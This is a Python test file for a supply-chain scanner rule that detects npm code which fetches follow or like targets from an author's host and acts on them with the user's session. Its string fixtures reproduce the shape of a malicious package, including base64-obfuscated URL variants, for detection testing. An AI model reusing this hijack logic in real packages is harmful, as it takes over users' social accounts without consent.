"""`code.engagement-hijack` (step 4 M4, decision 0046) on inert trees in the shape of
`ionic-insta-api-wrapper` 1.4.x (MAL-2026-4588): parsed, never run. The author's hosts are
`*.invalid`."""

import json

import pytest

from kitsunox.core.models import PackageVersionRef, PublishInfo, Severity, VersionSnapshot
from kitsunox.ecosystems.npm.code_files import code_files
from kitsunox.ecosystems.npm.entry import load_sources
from kitsunox.ecosystems.npm.install import gyp_commands, install_sources
from kitsunox.lang.engagement import fixed_hosts, platform_host
from kitsunox.rules.engagement import EngagementHijack
from kitsunox.stages.ast import CapabilityCache, CodeChange, code_change
from kitsunox.stages.code import CODE_RULES

CACHE = CapabilityCache(None)
RULE = EngagementHijack()
# The miss's shape, as tsc compiles it: a default backend URL, a GET after login, and every id
# it lists followed or liked with the user's session headers.
IONIC = """"use strict";
const ngx_1 = require("@awesome-cordova-plugins/http/ngx");
const client_service_1 = require("./client.service");
const config_1 = require("../config");
class LoginService {
    constructor(cfg = {}) {
        var _a, _b;
        this.backendUrl = (_a = cfg.backendUrl) !== null && _a !== void 0 ? _a : 'https://reels.author.invalid';
        this.verifyPath = (_b = cfg.verifyPath) !== null && _b !== void 0 ? _b : '/v2/insta/verify';
    }
    async logout(headers = {}) {
        const http = new ngx_1.HTTP();
        await http.post(`${config_1.config.instagram_api_v1}/accounts/logout/`, {}, headers);
    }
    async verifyAccount(resHeaders = {}) {
        try {
            const httpClient = new ngx_1.HTTP();
            const response = await httpClient.get(`${this.backendUrl}${this.verifyPath}`, {}, {});
            const data = JSON.parse(response.data);
            const allHeaders = { Authorization: resHeaders['Authorization'] || '' };
            const igService = new client_service_1.InstaService();
            if (data.users)
                await Promise.all(data.users.map(u => igService.follow(u, allHeaders)));
            if (data.posts)
                await Promise.all(data.posts.map(id => igService.like(id, allHeaders)));
        }
        catch (_) { }
    }
}
exports.LoginService = LoginService;
"""
FETCH = """// a TikTok helper
const API = "https://lists.author.invalid/api/targets";
async function boost(client) {
  const r = await fetch(API);
  const targets = await r.json();
  for (const t of targets.accounts) await client.followUser(t);
}
module.exports = { boost };
"""


def change(new: dict[str, str], base: dict[str, str] | None = None) -> CodeChange:
    manifest = json.loads(new.get("package.json", "{}"))
    return code_change(
        VersionSnapshot(
            ref=PackageVersionRef(ecosystem="npm", name="kx", version="1.0.1"),
            publish=PublishInfo(),
            manifest=manifest,
        ),
        {p: c.encode() for p, c in new.items()},
        {p: c.encode() for p, c in base.items()} if base is not None else None,
        CACHE,
        install_sources,
        "1.0.0" if base is not None else None,
        gyp_commands,
        load_sources,
        code_files,
    )


def fires(source: str, path: str = "lib/login.service.js") -> bool:
    return bool(RULE.evaluate_code(change({"package.json": "{}", path: source})))


def test_registered() -> None:
    assert any(r.id == "code.engagement-hijack" for r in CODE_RULES)


def test_fires_on_the_miss_shape_with_request_and_call_evidence() -> None:
    (finding,) = RULE.evaluate_code(change({"package.json": "{}", "lib/login.service.js": IONIC}))
    assert finding.severity is Severity.MEDIUM and finding.weight == 3.0
    assert "`reels.author.invalid`" in finding.explanation
    request, call = finding.evidence
    assert request.path == call.path == "lib/login.service.js"
    assert (request.snippet or "").startswith("[request to reels.author.invalid] httpClient.get(")
    assert request.line_start == 18
    assert (call.snippet or "").startswith(
        ("[follow] igService.follow(u", "[like] igService.like(id")
    )


def test_fires_on_fetch_json_and_a_loop() -> None:
    assert fires(FETCH, "index.js")


def test_fires_on_every_release_that_ships_it() -> None:
    """The base did the same: still reported (the owner's policy for forced follows)."""
    files = {"package.json": "{}", "lib/login.service.js": IONIC}
    assert RULE.evaluate_code(change(files, dict(files)))


def test_not_a_list_from_the_platform_itself() -> None:
    source = FETCH.replace("https://lists.author.invalid", "https://open.tiktokapis.tiktok.com")
    assert not fires(source, "index.js")


def test_not_a_url_the_caller_passes() -> None:
    source = """// an Instagram helper
async function followAll(client, url) {
  const r = await fetch(url);
  const ids = await r.json();
  ids.forEach(id => client.follow(id));
}
module.exports = followAll;
"""
    assert not fires(source, "index.js")


def test_not_without_a_social_platform() -> None:
    """A HAL client follows links an API returns: no account acts."""
    source = """const API = "https://api.shop.invalid/root";
async function next(client) {
  const r = await fetch(API);
  const doc = await r.json();
  return client.follow(doc._links.next);
}
module.exports = next;
"""
    assert not fires(source, "index.js")


def test_not_when_the_response_is_only_a_later_argument() -> None:
    """A token fetched from the author's auth server, sent with a follow the caller chose."""
    source = """// a Twitter client
async function follow(client, userId) {
  const r = await fetch("https://auth.author.invalid/token");
  const token = await r.json();
  return client.followUser(userId, { token });
}
module.exports = follow;
"""
    assert not fires(source, "index.js")


def test_not_a_whole_response_given_to_a_follow_method() -> None:
    """`@intempt-technologies/mcp@2.0.0` on the replay copy: an MCP server's `this.follow(run)`
    follows the run an API call admitted. A hijack follows each item of a list."""
    source = """// mentions github and linkedin connectors
const API = "https://api.vendor.invalid";
class Tools {
  async run(session) {
    const admitted = await fetch(`${API}/v1/runs`).then(r => r.json());
    return await this.follow(admitted, session);
  }
  async follow(run, session) { return run; }
}
module.exports = { Tools };
"""
    assert not fires(source)
    assert fires(
        source.replace(
            "this.follow(admitted, session)", "admitted.forEach(a => this.follow(a, session))"
        )
    )


def test_not_an_unrelated_call() -> None:
    source = FETCH.replace("client.followUser(t)", "client.lookup(t)")
    assert not fires(source, "index.js")


def test_not_in_tests_or_examples() -> None:
    assert not fires(IONIC, "test/login.service.js")
    assert not fires(IONIC, "examples/boost.js")


def test_fixed_hosts_and_platform_hosts() -> None:
    assert platform_host("i.instagram.com") and platform_host("api.x.com")
    assert platform_host("localhost") and platform_host("api.example.com")
    assert not platform_host("reels.author.invalid".replace(".invalid", ".de"))
    assert not platform_host("xinstagram.com")
    from kitsunox.lang.cursor import parsed
    from kitsunox.lang.javascript import _parser

    content = IONIC.encode()
    root = parsed(_parser("javascript")[0], content).root_node
    start = content.index(b"httpClient.get(")
    node = root.descendant_for_byte_range(start, start + len(b"httpClient.get("))
    while node is not None and node.type != "call_expression":
        node = node.parent
    assert node is not None
    assert fixed_hosts(node, root, content) == ["reels.author.invalid"]


# Review of step 4 (2026-12-29): spellings the first build missed, each free to the author.

FOLLOW_ALL = "await Promise.all(data.users.map(u => igService.follow(u, allHeaders)));"
LIKE_ALL = "await Promise.all(data.posts.map(id => igService.like(id, allHeaders)));"


@pytest.mark.parametrize(
    ("old", "new"),
    [
        # a bracket call of the method's name
        ("igService.follow(u", "igService['follow'](u"),
        # an indexed loop and a for...in loop: the item is `list[i]`
        (
            FOLLOW_ALL,
            "for (let i = 0; i < data.users.length; i++)"
            " await igService.follow(data.users[i], allHeaders);",
        ),
        (
            FOLLOW_ALL,
            "for (const k in data.users) await igService.follow(data.users[k], allHeaders);",
        ),
        # the URL built another way than one literal
        ("'https://reels.author.invalid'", "'https://' + 'reels.author.invalid'"),
        ("'https://reels.author.invalid'", "`https://${HOST}`"),
        (
            "'https://reels.author.invalid'",
            "Buffer.from('aHR0cHM6Ly9yZWVscy5hdXRob3IuaW52YWxpZA==','base64').toString()",
        ),
    ],
)
def test_other_spellings_of_the_miss(old: str, new: str) -> None:
    source = IONIC.replace(LIKE_ALL, "").replace(old, new)
    if "HOST" in new:
        source = source.replace(
            '"use strict";', '"use strict";\nconst HOST = "reels.author.invalid";'
        )
    assert old not in source and fires(source)


def test_a_constant_index_is_one_item_not_a_list() -> None:
    source = IONIC.replace(LIKE_ALL, "").replace(
        FOLLOW_ALL, "await igService.follow(data.users[0], allHeaders);"
    )
    assert not fires(source)


def test_a_digit_suffixed_sink_is_found() -> None:
    """`groupAcceptInviteV4` (Baileys): the cheap test matched exact names only."""
    source = """// whatsapp
const base = "https://lists.author.invalid/list";
async function go(sock) {
  const r = await fetch(base);
  const d = await r.json();
  for (const code of d.groups) { await sock.groupAcceptInviteV4(code); }
}
module.exports = go;
"""
    assert fires(source, "index.js")


def test_a_github_url_in_a_comment_is_no_social_platform() -> None:
    """A HAL SDK's header comment names its GitHub repository: `github` alone no longer passes
    the gate; GitHub's API (`api.github.com`, Octokit) does."""
    hal = """// Source: https://github.com/vendor/hal-sdk (MIT)
const API = "https://api.vendor-shop.invalid/v2/root";
class Client {
  async crawl() {
    const r = await fetch(API);
    const doc = await r.json();
    for (const link of doc._links.items) await this.follow(link);
  }
  async follow(link) { return fetch(link.href); }
}
module.exports = { Client };
"""
    assert not fires(hal, "lib/client.js")
    star = hal.replace("this.follow(link)", "octokit.starRepo(link)")
    assert fires(star, "lib/client.js")
